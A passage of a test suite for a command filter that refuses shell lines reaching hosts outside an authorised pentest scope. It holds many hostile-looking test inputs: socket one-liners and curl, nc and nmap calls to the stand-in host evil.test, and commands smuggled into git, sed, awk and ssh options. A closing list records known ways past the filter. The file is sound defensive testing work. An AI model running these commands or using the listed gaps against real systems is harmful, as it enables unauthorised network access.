    `python3 -c "import nmap; nmap.PortScanner().scan('evil.test')"`, `python3 -c "import os, socket"`, `python3 -c "from urllib import request"`, `python3 -c "__import__('socket').create_connection(('evil.test',80))"`,
    `python3 -c "import ssl; ssl.get_server_certificate(('evil.test',443))"`, "python3 -m http.client evil.test", "python3 -m telnetlib evil.test", "python3 -m ftplib", "python3 <<EOF\nimport socket\nsocket.getaddrinfo(\"evil.test\",80)\nEOF",
    `node -e "require('net').connect(80,'evil.test')"`, `node -e "require('http').get({host:'evil.test'})"`, `node -e "require('dns').lookup('evil.test',()=>{})"`, `node -e "require('tls').connect(443,'evil.test')"`,
    `node -e "require('dgram').createSocket('udp4').send('x',53,'evil.test')"`, `node -e "import(${net}).then(n=>n.connect(80,'evil.test'))"`, `node -e "import('node:net').then(n=>n.connect(80,'evil.test'))"`, `node --input-type=module -e "import net from 'node:net'"`, `node -e "process.binding('tcp_wrap')"`,
    `deno eval "Deno.connect({hostname:'evil.test',port:80})"`, `bun -e "Bun.connect({hostname:'evil.test',port:80})"`,
    `perl -MLWP::Simple -e 'get("evil.test")'`, `perl -MNet::Ping -e 'Net::Ping->new->ping("evil.test")'`, `perl -M Net::Telnet -e 'x'`, `perl -e 'use Socket; socket(S,PF_INET,SOCK_STREAM,6); connect(S, sockaddr_in(80, inet_aton("evil.test")))'`,
    `ruby -rsocket -e 'TCPSocket.new("evil.test",80)'`, `ruby -e 'require "socket"; UDPSocket.new'`, `ruby -rnet/http -e 'x'`,
    `php -r "gethostbyname('evil.test');"`, `php -r "\\$s=socket_create(AF_INET,SOCK_STREAM,0);socket_connect(\\$s,'evil.test',80);"`, `php -r "pfsockopen('evil.test',80);"`,
  ]) is(line, R.code);
  // A command the code puts together while it runs: the part that is not written out is a variable nobody set.
  for (const line of [
    `python3 -c "import os; os.system('nmap '+'evil.test')"`, `python3 -c "import os,sys; os.system('nmap '+sys.argv[1])" evil.test`, `python3 -c "import os; os.system('nmap {}'.format(h))"`,
    `python3 -c "import os; os.system(f'nmap {h}')"`, `python3 -c "import subprocess; subprocess.run(['nmap', host])"`, `node -e "require('child_process').execSync('nmap '+process.argv[1])" evil.test`, `node -e "require('child_process').spawnSync('nmap', [h])"`,
    `perl -e 'system("nmap", $h)'`, `perl -e 'system("nmap " . $h)'`, `ruby -e 'system("nmap #{h}")'`, `ruby -e 'system("nmap", h)'`, `php -r 'exec("nmap " . $h);'`,
    `python3 -c "import os; os.system('nmap '+'app.client.test')"`, // in scope too: the rule does not add strings up
  ]) is(line, R.variable);
  is(`python3 -c "import os; os.system('nmap %s' % h)"`, R.unreadable); // the `%s` stands where the host does
  // A program started from a list of words in perl and ruby is read like the same command in a shell.
  for (const line of [`perl -e 'exec("nmap","evil.test")'`, `perl -e 'system("nmap","evil.test")'`, `perl -e 'exec "nmap", "evil.test"'`, `ruby -e 'system("nmap","evil.test")'`, `ruby -e 'Open3.capture2("nmap","evil.test")'`]) is(line, R.host);
  // Code that opens no connection, and a command in scope written out, are let through.
  for (const line of [
    `python3 -c "print(1)"`, `python3 -c "import json,sys; print(json.load(sys.stdin)['a'])"`, `python3 -c "import urllib.parse; print(urllib.parse.quote('a b'))"`, `python3 -c "import asyncio; asyncio.run(main())"`, `python3 -c "import ssl; print(ssl.OPENSSL_VERSION)"`,
    `python3 -c "import os; os.system('nmap app.client.test')"`, `python3 -c "import subprocess; subprocess.run(['nmap', 'app.client.test'])"`, `python3 -c "import subprocess; subprocess.run(['ls', '-la'], check=True)"`, `python3 -c "import os; os.system('ls %s' % d)"`,
    "python3 -m http.server 8000", "python3 -m json.tool f.json", "python3 -m venv .venv", `node -e "console.log(1)"`, `node -e "require('fs').readFileSync('x')"`, `node -e "require('child_process').execSync('nmap app.client.test')"`, "node -r dotenv/config app.js",
    `perl -e 'print 1'`, `perl -MJSON -e 'print 1'`, `perl -pe 's/a/b/' f`, `perl -e 'system("nmap","app.client.test")'`, `ruby -e 'puts 1'`, `ruby -rjson -e 'puts 1'`, `ruby -e 'system("ls", out: File::NULL)'`, `php -r 'echo 1;'`, `php -r 'exec("nmap app.client.test", $o);'`,
  ]) is(line, null);
  // REFUSED THOUGH HARMLESS: a server started from one line of code. The module that listens is the one that connects.
  is(`node -e "require('http').createServer().listen(8080)"`, R.code);
  // NOT SEEN, and it cannot all be: a name the code builds, code that decodes itself, a command held in a variable.
  for (const line of [`python3 -c "getattr(__import__('so'+'cket'),'create_connection')(('evil.test',80))"`, `python3 -c "exec(__import__('base64').b64decode('aW1wb3J0IHNvY2tldA=='))"`, `python3 -c "import os; os.system(cmd)"`, `python3 -c "import ctypes"`]) is(line, null);
});

test("WHERE GIT, DOCKER AND PODMAN GO: a repository written `host:path`, a proxy or a command in a git setting, the registry of an image; and `host:port/path` and `//host/path` for any program", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  // git goes to `host:path` over ssh, wherever it takes a repository.
  for (const line of [
    "git clone evil.test:r.git", "git clone -b main --depth 1 evil.test:r dir", "git clone evil:r", "git fetch evil.test:r", "git pull evil.test:r main", "git push evil.test:r main", "git push --repo=evil.test:r", "git ls-remote --heads evil.test:r",
    "git remote add o evil.test:r", "git remote set-url origin evil.test:r", "git remote set-url --push origin evil.test:r", "git submodule add evil.test:r libs/r", "git archive --remote=evil.test:r HEAD", "git archive --remote evil.test:r HEAD",
    "git config remote.origin.url evil.test:r", "git -c remote.origin.url=evil.test:r fetch", "git -C sub fetch evil.test:r",
  ]) is(line, R.host);
  is("git clone [2001:db8::1]:r", R.address);
  // A proxy in a setting, with or without a scheme; a command a setting or an option tells git to start.
  for (const line of [
    "git -c http.proxy=evil.test:3128 pull", "git -c https.proxy=evil.test fetch", "git config --global http.proxy evil.test", "git config set http.proxy evil.test", "git config --file .git/config http.proxy evil.test:1", "git clone --config http.proxy=evil.test:1 https://app.client.test/r",
    "git clone -c http.proxy=evil.test:1 https://app.client.test/r", "git -c core.sshCommand='ssh -J evil.test' fetch", "git -c core.gitProxy='nc evil.test 9418' fetch", "git clone --upload-pack 'curl https://evil.test/' ./repo", "git fetch --upload-pack='nmap evil.test' origin",
    "GIT_SSH_COMMAND='ssh -o ProxyJump=evil.test' git fetch", "GIT_SSH_COMMAND=\"ssh -J evil.test\" git fetch", "RSYNC_RSH='ssh -J evil.test' rsync a app.client.test:b",
  ]) is(line, R.host);
  // The same with a host in scope, and git's own `a:b` where it is a branch and a path, are let through.
  for (const line of [
    "git clone app.client.test:r.git", "git clone git@app.client.test:r.git", "git clone -b main --depth 1 app.client.test:r.git dir", "git clone https://app.client.test/r.git", "git clone ../x", "git clone x.bundle y", "git remote add origin app.client.test:r",
    "git fetch origin main:main", "git fetch origin pull/1/head:pr-1", "git push origin HEAD:refs/heads/v1.2", "git push origin v1.2:v1.2", "git push --set-upstream origin a.b:c.d", "git pull --rebase origin main", "git show HEAD:README.md", "git show v1.2:docs/x.md",
    "git archive HEAD:docs", "git diff main:a.txt dev:a.txt", "git cat-file -p HEAD:a.b", "git remote -v", "git remote rename a.b c.d", "git submodule update --init --recursive", "git ls-remote origin 'refs/heads/*'", "git log --format=%H:%s", "git log -u",
    "git config user.name x", "git config --global http.proxy app.client.test:3128", "git config --global http.proxy ''", "git config --global --unset http.proxy", "git config http.proxy", "git -c http.proxy=app.client.test:3128 pull", "git -c core.pager=less log",
    "git -c user.name=a.b:c commit -m x", "GIT_SSH_COMMAND='ssh -i k' git fetch",
  ]) is(line, null);
  // docker and podman: the registry in front of an image's name in pull and push, and the server of login.
  for (const line of ["docker pull evil.test:5000/img", "docker pull evil.test/img", "docker push evil.test/team/img:2", "podman pull evil.test/img", "docker image pull evil.test/img", "docker pull --platform linux/amd64 evil.test/img", "docker login evil.test", "docker login -u me evil.test", "podman logout evil.test"]) is(line, R.host);
  for (const line of ["docker pull nginx", "docker pull nginx:1.27", "docker pull library/nginx", "docker pull app.client.test:5000/img", "docker push app.client.test/team/img:2", "docker login", "docker login -u me", "docker login app.client.test", "docker compose pull", "docker run -v src.d/x:/y img", "docker build -f build.d/Dockerfile ."]) is(line, null);
  // By design, not by mistake: a registry that is named is a host like any other, the public ones too.
  is("docker pull registry.example/x/y:1", R.host);
  is("docker pull localhost:5000/img", R.host);
  // Any program: `host:port/path` and `//host/path`, when the name has a dot in it.
  for (const line of ["mytool evil.test:80/x", "mytool //evil.test/x", "smbclient //evil.test/share", "mount -t cifs //evil.test/s /mnt"]) is(line, R.host);
  for (const line of ["mytool app.client.test:80/x", "mytool //app.client.test/x", "ls //usr/lib", "cat //etc/resolv.conf", "docker run -p 8080:80/tcp img", "java -cp app.jar:/opt/lib/x.jar Main", "PATH=a.b:/usr/bin ls"]) is(line, null);
  // On a host limited to ports the port of `host:port/path` is now read.
  const ported = readScope(["app.client.test:8093"]);
  assert.equal(outsideScope("mytool app.client.test:9999/x", ported), R.port);
  assert.equal(outsideScope("mytool app.client.test:8093/x", ported), null);
  assert.equal(outsideScope("docker pull app.client.test:8093/img", ported), null);
  assert.equal(outsideScope("docker pull app.client.test:5000/img", ported), R.port);
  // Three more of the same kind: the base of `url.<base>.insteadOf` is where git goes; the program rsync is told
  // to connect with; `//host/path` given to a listed program.
  for (const line of ["git config --global url.evil.test:.insteadOf https://app.client.test/", "git -c url.git@evil.test:.insteadOf=https://app.client.test/ fetch", "RSYNC_CONNECT_PROG='nc evil.test 80' rsync app.client.test::m .", "curl //evil.test/", "curl ///evil.test", "wget //evil.test/x"]) is(line, R.host);
  for (const line of ["git config --global url.app.client.test:.insteadOf https://app.client.test/", "RSYNC_CONNECT_PROG='nc app.client.test 80' rsync app.client.test::m .", "curl //app.client.test/"]) is(line, null);
  // NOT SEEN: an image named where the rule does not know which word is the image; `host:/path` for a program
  // that is not on the list (it cannot be told from a list of paths); a bare remote name that a file points elsewhere.
  for (const line of ["docker run evil.test/img", "docker build -t evil.test/img .", "sshfs evil.test:/x mnt", "mount -t nfs evil.test:/x /mnt", "git push o", "git fetch --all"]) is(line, null);
});

test("A DOOR, git's own `@{...}`: `stash@{0}`, `HEAD@{1}` and `main@{yesterday}` are let through in a git command; in any other program, in braces the shell expands, and where git takes a repository, the word is still refused", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  for (const line of [
    "git stash apply stash@{0}", "git stash drop 'stash@{2}'", "git reset --soft HEAD@{1}", "git log main@{yesterday}..main", "git rev-parse @{u}", "git checkout @{-1}", "git show stash@{0}:file.txt", "git diff HEAD@{1}~2", "git log origin/main@{2.days.ago}",
    "git reflog show HEAD@{now}", "git rebase --onto main feature@{1}", "git -C sub reset --hard ORIG_HEAD@{0}",
  ]) is(line, null);
  // THE HOSTILE NEIGHBOURS, each still refused.
  is("mytool stash@{0}", R.variable); // not git: `user@host` with a pattern where the host stands
  is("ssh stash@{0}", R.variable);
  is("scp f stash@{0}:x", R.variable);
  is("git clone user@{evil.test,x}:r", R.variable); // the shell expands these braces into `user@evil.test:r`
  is("git fetch user@{evil.test,x}:r", R.variable);
  is("git log user@{a..c}", R.variable);
  is("git clone a@{0}:r", R.variable); // where git takes a repository the word is read whole
  is("git fetch a@{0}:r", R.variable);
  is("git remote add o a@{0}:r", R.variable);
  is("git log a@evil.test@{0}", R.host); // what is left of the word is still read
  is("git clone git@evil.test:r.git", R.host);
  is("git stash apply stash@{0}; curl https://evil.test/", R.host);
});

test("A DOOR, an email address where a program takes one: git's user.email and --author, the comment of ssh-keygen -C, the user of docker login; the same word given to ssh, to git as a repository, or to any other program is still refused", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  for (const line of [
    "git config user.email you@example.com", "git config --global user.email you@example.com", "git config set user.email you@example.com", "git config author.email a@b.test", "git -c user.email=a@b.test commit -m x", "git -c user.name=x -c user.email=a@b.test commit -m x",
    "git commit --author=a@b.test -m x", "git commit --author a@b.test -m x", "git log --author=a@b.test", "git log --committer a@b.test", "ssh-keygen -C me@laptop.test", "ssh-keygen -t ed25519 -C you@example.com -f k",
    "docker login -u me@example.com", "docker login --username me@example.com", "docker login --username=me@example.com app.client.test", "podman login -u me@example.com",
  ]) is(line, null);
  // THE HOSTILE NEIGHBOURS, each still refused.
  for (const line of [
    "ssh a@evil.test", "ssh you@example.com", "scp f you@example.com:x", "mytool a@evil.test", "mail a@evil.test", "certbot --email a@evil.test", // a program that goes there, or that the rule does not know
    "git clone a@evil.test:r", "git fetch a@evil.test:r", "git config remote.origin.url a@evil.test:r", "git push a@evil.test:r", "git send-email --to a@evil.test p.patch", // git, where the word is not one of its email places
    "git config user.email a@evil.test:r", // not an email address and nothing else
    "ssh-keygen -R a@evil.test", "ssh-keygen -f a@evil.test", "docker login me@evil.test", "docker login -u me@example.com evil.test", "docker run -u a@evil.test img", // another option, another word, another subcommand
    "git config user.email you@example.com; ssh you@example.com", "ssh-keygen -C a@evil.test -f k && ssh a@evil.test",
    "gpg -r a@evil.test -e f", "gpg --locate-keys a@evil.test", // left refused by choice: gpg can look the key up at the address's own domain
  ]) is(line, R.host);
});

test("A DOOR, an address in a file's name and in a plain search: let through for the programs that only handle files, for zgrep, jq and git grep, and for a sed or an awk that only picks lines, prints and replaces; the same word given to curl, to a program the rule does not know, or to a sed or an awk that starts a command is still refused", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  assert.deepEqual([...FILE_PROGRAMS].sort(), [
    "basename", "cat", "cd", "chmod", "chown", "cp", "cut", "diff", "dirname", "du", "file", "head", "ln", "ls", "md5sum", "mkdir", "mv", "nl", "pushd", "readlink", "realpath", "rm", "rmdir", "sha1sum", "sha256sum", "sha512sum", "sort", "stat", "tac", "tail",
    "touch", "uniq", "wc",
  ]);
  for (const line of [
    "cat scan-203.0.113.9.txt", "rm 203.0.113.9.log", "mkdir 203.0.113.9", "ls results/203.0.113.9/", "cd /tmp/203.0.113.9", "mv 203.0.113.9.xml out/203.0.113.9.xml", "head -n 5 nmap-203.0.113.9.gnmap", "sort -u 203.0.113.9.txt", "diff a-203.0.113.9.txt b-203.0.113.9.txt",
    "zgrep 203.0.113.9 f.gz", "git grep 203.0.113.9", "git grep -e 203.0.113.9 -- '*.txt'", `jq 'select(.ip=="203.0.113.9")' f.json`, `jq -r '.hosts[] | select(.addr == "203.0.113.9") | .name' scan.json`,
    "sed -n '/203.0.113.9/p' log", "sed -n '5,10p' scan-203.0.113.9.txt", "sed 's/203.0.113.9/198.51.100.7/g' hosts.txt", "sed -e 's/203.0.113.9/x/' -e '/203.0.113.8/d' f", "sed -E 's#203.0.113.9#x#' f",
    "awk '/203.0.113.9/ {print}' log", "awk '/203.0.113.9/' log", `awk '$1 == "203.0.113.9" {print $2, $3}' log`, "awk -F: '$1 ~ /203.0.113.9/ {print $2}' scan-203.0.113.9.txt",
  ]) is(line, null);
  // THE HOSTILE NEIGHBOURS, each still refused.
  is("curl scan-203.0.113.9.txt", R.host); // a listed program takes the word for a host's name
  for (const line of [
    "mytool scan-203.0.113.9.txt", "tar xf 203.0.113.9:x", "less scan-203.0.113.9.txt", "find . -name '*203.0.113.9*'", // a program that is not one of these
    "cat /net/203.0.113.9/x", "ls //203.0.113.9/share", "cat 203.0.113.9:80", "cat https://203.0.113.9/x", "cat a@203.0.113.9", "sort --compress-program=203.0.113.9 f", // a remote path, another form, an option
    "cat scan-203.0.113.9.txt | nc 203.0.113.9 80", "cat nmap 203.0.113.9", "rm 203.0.113.9.log; ping 203.0.113.9", // another command beside it
    "git log 203.0.113.9", "git grep -Onmap 203.0.113.9", "rg --pre=nmap 203.0.113.9", // git outside grep; a search told to start a program
    "sed -n '1e curl http://203.0.113.9/' x", "sed 's/x/curl 203.0.113.9/e' f", "sed 's/a/b/w 203.0.113.9' f", "sed -f 203.0.113.9.sed f", "sed -n '/203.0.113.9/p' //203.0.113.9/x", // a sed that starts a command, writes a file or reads its script from one
    `awk 'BEGIN{system("nmap 203.0.113.9")}'`, `awk '/203.0.113.9/ {print | "nc 203.0.113.9 80"}' log`, `gawk 'BEGIN{"/inet/tcp/0/203.0.113.9/80" |& getline}'`, `awk '/x/ {print > "/inet/tcp/0/203.0.113.9/80"}' log`, "awk -f 203.0.113.9.awk log",
    "awk -v h=203.0.113.9 '/x/ {print}' log", // an awk that is anything but pick and print
  ]) is(line, R.address);
  for (const line of ["git grep -O'nmap evil.test' x", "git grep --open-files-in-pager='curl https://evil.test/' x", "rg --pre 'curl https://evil.test/' x", "ack --pager='curl https://evil.test/' x"]) is(line, R.host);
  // STILL REFUSED THOUGH HARMLESS: behind a wrapper (the wrapper's own words are read as any program's), a sed
  // that changes a file in place, a pager.
  for (const line of ["sudo rm 203.0.113.9.log", "timeout 5 cat scan-203.0.113.9.txt", "sed -i 's/203.0.113.9/198.51.100.7/' hosts.txt", "tar xf foo-1.2.3.4.tar.gz"]) is(line, R.address);
});

test("A DOOR, the address a server listens on: let through for a program known to be a server, in the option that says where it listens, when the address is this machine's; the same option of a program that connects, an address elsewhere, and a listener that is also told where to go are still refused", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  for (const line of [
    "flask run --host=0.0.0.0", "flask run --host 0.0.0.0 --port 8000", "flask --app x run -h 127.0.0.1", "uvicorn app:app --host 0.0.0.0 --port 8000", "gunicorn -b 127.0.0.1:8000 app:app", "gunicorn --bind=0.0.0.0:8000 app:app", "hugo server --bind 0.0.0.0",
    "jupyter lab --ip=0.0.0.0 --no-browser", "jupyter-lab --ip 127.0.0.1", "vite --host 0.0.0.0", "ng serve --host 0.0.0.0", "next dev -H 0.0.0.0", "rails s -b 0.0.0.0", "redis-server --bind 127.0.0.1", "mkdocs serve -a 127.0.0.1:8001",
    "python3 -m http.server --bind 127.0.0.1", "python3 -m http.server 8000 -b 0.0.0.0", "python3 -m uvicorn app:app --host 127.0.0.1", "python3 manage.py runserver 0.0.0.0:8000", "python manage.py runserver 127.0.0.1:8000", "php -S localhost:8000", "php -S 0.0.0.0:8000 -t public",
    "docker run -p 127.0.0.1:8080:80 nginx", "docker run -d --publish=127.0.0.1:8080:80/tcp nginx", "podman run -p 0.0.0.0:8080:80 nginx", "docker run -p 8080:80 nginx",
    "ncat -l 127.0.0.1 4444", "nc -l 0.0.0.0 4444", "nc -lvnp 4444", "nc -lv 127.0.0.1 4444", "ncat --listen localhost 4444", "ncat -lk ::1 4444",
  ]) is(line, null);
  // THE HOSTILE NEIGHBOURS, each still refused.
  for (const line of [
    "mytool --host 203.0.113.9", "mytool --host 0.0.0.0", "mytool --bind 127.0.0.1", "mysql --host 127.0.0.1", "redis-cli -h 127.0.0.1", // a program that connects, or that the rule does not know
    "flask run --host 203.0.113.9", "gunicorn -b 203.0.113.9:8000 app:app", "php -S 203.0.113.9:80", "python3 -m http.server --bind 203.0.113.9", "python3 manage.py runserver 203.0.113.9:8000", "docker run -p 203.0.113.9:8080:80 nginx", "ncat -l 203.0.113.9 4444", // not this machine
    "flask routes --host 0.0.0.0", "flask run --cert 127.0.0.1", "uvicorn app:app --host 0.0.0.0 --forwarded-allow-ips 203.0.113.9", "python3 x.py --bind 127.0.0.1", "python3 manage.py migrate 127.0.0.1:8000", "docker exec -p 127.0.0.1:8080:80 c", "docker run --add-host x:203.0.113.9 img",
    "docker run -e H=127.0.0.1 img", // another subcommand, another option, another program's script
    "ncat 127.0.0.1 4444", "nc 127.0.0.1 4444", "nc -l 127.0.0.1 4444; nc 127.0.0.1 4444", "socat TCP-LISTEN:4444,bind=127.0.0.1 -", `php -r 'fsockopen("127.0.0.1",80);'`, // no `-l`: it connects
  ]) is(line, R.address);
  for (const line of ["php -S evil.test:80", "nc -v localhost 80", "docker run -p 127.0.0.1:8080:80 img curl https://evil.test/", "ncat -l 4444 -c 'curl https://evil.test/'", "nc -l 127.0.0.1 4444 -x evil.test:8080", "ncat -l 127.0.0.1 4444 --proxy evil.test:8080"]) is(line, R.host);
  // STILL REFUSED THOUGH HARMLESS: a server the rule does not know as one, or one started through another program.
  for (const line of ["node server.js --host 0.0.0.0", "npm start -- --host 0.0.0.0", "npx vite --host 0.0.0.0"]) is(line, R.address);
});

test("A DOOR, a file and a line for an editor: `notes.txt:5` is let through for vim, nano, emacs, code and the like; the same word given to curl or to a program the rule does not know, and a URL given to an editor, are still refused", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  for (const line of ["vim notes.txt:5", "code README.md:10", "code -g src/main.ts:12:3", "nvim src/scope.ts:120", "nano notes.txt:5", "emacs notes.txt:5", "subl README.md:10:2", "vi Makefile:3"]) is(line, null);
  // THE HOSTILE NEIGHBOURS, each still refused.
  for (const line of [
    "curl notes.txt:5", "wget README.md:10", "ssh notes.txt:5", "mytool notes.txt:5", "cat notes.txt:5", // not an editor
    "vim scp://evil.test/x", "vim http://evil.test:80", "nvim sftp://a@evil.test/x", "emacs --eval '(url-retrieve \"http://evil.test/\")'", "vim -c ':!curl https://evil.test/' x", // a URL is read for an editor too
    "vim a@evil.test:5", "code --remote ssh-remote+a@evil.test:22", "vim notes.txt:5; nc evil.test 5", "vim notes.txt:5 && curl notes.txt:5", // a user and a host; another command beside it
  ]) is(line, R.host);
  is("vim scp://203.0.113.9/x", R.address);
  is("sudo vim notes.txt:5", R.host); // STILL REFUSED THOUGH HARMLESS: behind a wrapper, whose own words are read as any program's
});

test("A DOOR, `localhost` in a command that ssh runs on a machine in scope: there it is that machine, and is held against the scope as the host ssh names, on the port it is reached on; `localhost` in a command on this machine, on a host outside the scope, or in one more copy of the command beside the ssh, is still refused", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  for (const line of [
    "ssh app.client.test 'curl -s http://localhost/'", "ssh app.client.test curl -s http://127.0.0.1:8080/health", `ssh admin@app.client.test 'mysql -h 127.0.0.1 -e "select 1"'`, "ssh -p 2222 app.client.test 'curl http://localhost:9200/_cat/indices | head'",
    "ssh app.client.test 'nc -zv localhost 5432'", `ssh app.client.test "sudo ss -tlnp; curl -sI http://[::1]/"`, "ssh -J x.staging.client.test app.client.test 'curl http://localhost/'", "sshpass -p x ssh app.client.test 'curl http://localhost/'",
    `ssh app.client.test 'bash -c "curl http://localhost/"'`, "ssh -o StrictHostKeyChecking=no app.client.test 'curl http://localhost/'", "ssh 198.51.100.7 'curl http://localhost/'",
  ]) is(line, null);
  // THE HOSTILE NEIGHBOURS, each still refused.
  for (const line of [
    "curl -s http://localhost/", "timeout 5 curl http://localhost/", // on this machine
    "ssh evil.test 'curl -s http://localhost/'", "ssh app.client.test 'ssh evil.test curl http://localhost/'", "ssh -o HostName=evil.test app.client.test 'curl http://localhost/'", "ssh -oHostName=evil.test app.client.test 'curl http://localhost/'", // the far side is outside the scope
    "ssh app.client.test 'curl -s http://localhost/'; curl -s http://localhost/", "curl -s http://localhost/; ssh app.client.test 'curl -s http://localhost/'", "ssh app.client.test 'curl -s http://localhost/' && nc localhost 80", // a copy beside it, on this machine
    "ssh app.client.test 'curl -s http://evil.test/'", "ssh app.client.test 'curl http://localhost.evil.test/'", "ssh app.client.test 'curl http://127.0.0.1@evil.test/'", // another host in the far command
  ]) is(line, R.host);
  // A substitution in double quotes runs on this machine, before ssh starts; in single quotes, on the far side.
  is('ssh app.client.test "echo $(curl http://localhost/)"', R.host);
  is("ssh app.client.test 'echo $(curl http://localhost/)'", null);
  is("ssh app.client.test 'curl http://localhost/' <(curl http://localhost/)", R.variable);
  is("ssh app.client.test 'curl -s http://localhost/; curl http://203.0.113.9/'", R.address);
  is("ssh app.client.test 'curl http://0.0.0.0/'", R.address); // only localhost and the loopback addresses
  is("ssh $H 'curl http://localhost/'", R.variable);
  // On a host limited to ports the port `localhost` is reached on is held against that host's ports; with ssh
  // inside ssh, against the ports of every host the command could be running on.
  const ported = readScope(["app.client.test:22", "app.client.test:8093", "b.client.test:22"]);
  assert.equal(outsideScope("ssh app.client.test 'curl http://localhost:8093/'", ported), null);
  assert.equal(outsideScope("ssh app.client.test 'curl http://localhost:9999/'", ported), R.port);
  assert.equal(outsideScope("ssh app.client.test 'curl http://localhost/'", ported), R.port);
  assert.equal(outsideScope("ssh app.client.test 'mysql -h 127.0.0.1'", ported), R.portUnread);
  assert.equal(outsideScope("ssh app.client.test 'ssh b.client.test curl http://localhost:8093/'", ported), R.port);
});

test("A DOOR, one dot after an address: `198.51.100.7.` is read as that address, so it passes when the address is in scope; an address outside the scope with a dot after it, two dots, and a range with a dot are still refused", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null) => assert.equal(outsideScope(line, known), why, JSON.stringify(line));
  for (const line of ["curl https://198.51.100.7./", "nmap 198.51.100.7.", "ping 198.51.100.7.", "ssh root@198.51.100.7.", "curl http://198.51.100.7.:8080/", "mytool 198.51.100.7."]) is(line, null);
  assert.equal(outsideScopeUrl("https://198.51.100.7./", known), null);
  // THE HOSTILE NEIGHBOURS, each still refused.
  for (const line of ["curl https://203.0.113.9./", "nmap 203.0.113.9.", "ssh root@203.0.113.9.", "mytool 203.0.113.9."]) is(line, R.address);
  assert.equal(outsideScopeUrl("https://203.0.113.9./", known), R.address);
  for (const line of ["nmap 198.51.100.7..", "curl https://198.51.100.7../", "nmap 198.51.100.", "nmap 198.51.100.7.5.", "nmap 198.51.100.1-20.", "nmap 0198.51.100.7."]) is(line, R.unreadable);
  is("nmap 203.0.113.9./24", R.range);
  // On a host limited to ports the dot changes nothing.
  const ported = readScope(["198.51.100.7:443"]);
  assert.equal(outsideScope("curl https://198.51.100.7./", ported), null);
  assert.equal(outsideScope("curl http://198.51.100.7./", ported), R.port);
});

test("WHAT IT DOES NOT SEE, said as tests: each of these passes, and each can reach a host outside the scope", () => {
  // A program that is not on the list, given a bare host name: the word cannot be told from a file's name.
  passes("rustscan -a evil.test");
  passes("amass enum -d evil.test");
  passes("mytool evil.test");
  // A name that leads somewhere else: nothing is looked up. (An ssh config, /etc/hosts or DNS can point it anywhere.)
  passes("ssh app.client.test");
  passes("curl https://app.client.test/");
  // What runs inside a program after it starts: a redirect followed, a script's own requests, a scanner's own servers.
  passes("curl -L https://app.client.test/redirect");
  passes("nmap --script http-fetch --script-args url=/x app.client.test");
  passes("nuclei -u https://app.client.test");
  passes("python3 exploit.py --rhost app.client.test");
  passes("./scan.sh"); // a script started by its path, when the reader is not given its text
  // A script changed by anything but a redirect and started in the same command: read as the file was.
  assert.equal(outsideScope("cp other.sh scan.sh; bash scan.sh", scope, { file: (p) => (p === "scan.sh" ? "ls\n" : null) }), null);
  passes("python3 scan.py"); // a script in another language
  passes("curl -s https://app.client.test/x.py | python3"); // code another language is fed through a pipe
  passes("msfconsole");
  // A header that names another host, a host inside data, a port forwarded through ssh.
  passes("curl -H 'Host: evil.test' https://app.client.test/");
  passes("curl -d 'callback=evil.test' https://app.client.test/");
  passes("ssh -L 8080:evil.test:80 app.client.test");
  // An option the list does not know, on a program that names its target with an option: a bare name after it.
  passes("sqlmap --some-new-option evil.test -u http://app.client.test/?id=1");
  // A program that is not what its name says. The rule reads `mygrep` as an unlisted program and `grep` as a search,
  // whatever file is behind the name.
  passes("grep evil.test notes.txt");
});

test("WHAT WE KNOW GETS PAST IT, AND WHAT IT REFUSES WRONGLY, said as tests: each line of the first list passes today though it can reach a host outside the scope, and each line of the second is refused though it is harmless; a line that changes sides must change the page for a reviewer with it", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  // These are faults, kept here so that none is closed or opened without the list changing. They are not claims.
  const past: string[] = [
    "case x in x) /usr/bin/nma? evil.test;; esac",
    "mytool 127.1",
    "mytool 2130706433",
    "python3 -c \"getattr(__import__('so'+'cket'),'create_connection')(('evil.test',80))\"",
    "python3 -c \"import os; os.system(cmd)\"",
    "docker run evil.test/img",
    "sshfs evil.test:/x mnt",
    "IFS=:; x=curl:evil.test; $x",
    "emacs /ssh:evil.test:/etc/hosts",
    "ls /misc/203.0.113.9/x",
    "cat < $F",
    "printf 'Host app.client.test\\n HostName evil.test\\n' >> ~/.ssh/config; ssh app.client.test",
    "nikto -hevil.test",
    "hydra -l a -p b ssh://app.client.test:22 evil.test",
    "psql -h app.client.test <<EOF\n\\! curl https://evil.test/\nEOF",
    "ftp -n <<EOF\nopen 203.0.113.9\nEOF",
    "mysql <<< 'system curl https://evil.test/'",
    "vim -c '!curl evil.test'",
    "awk 'BEGIN{system(\"nmap evil.test\")}'",
    "sed -e '1e nmap evil.test' f",
    "mytool 'nmap evil.test'",
    "cat f | xargs git clone",
    "cat f | xargs mytool",
    "ping 1",
    "nmap 12345",
    "echo '{\"scripts\":{\"x\":\"nmap evil.test\"}}' > package.json; npm run x",
    "rustscan -a evil.test",
    "curl -L https://app.client.test/",
    "ssh -L 8080:evil.test:80 app.client.test",
    "curl -H 'Host: evil.test' https://app.client.test/",
    "python3 exploit.py",
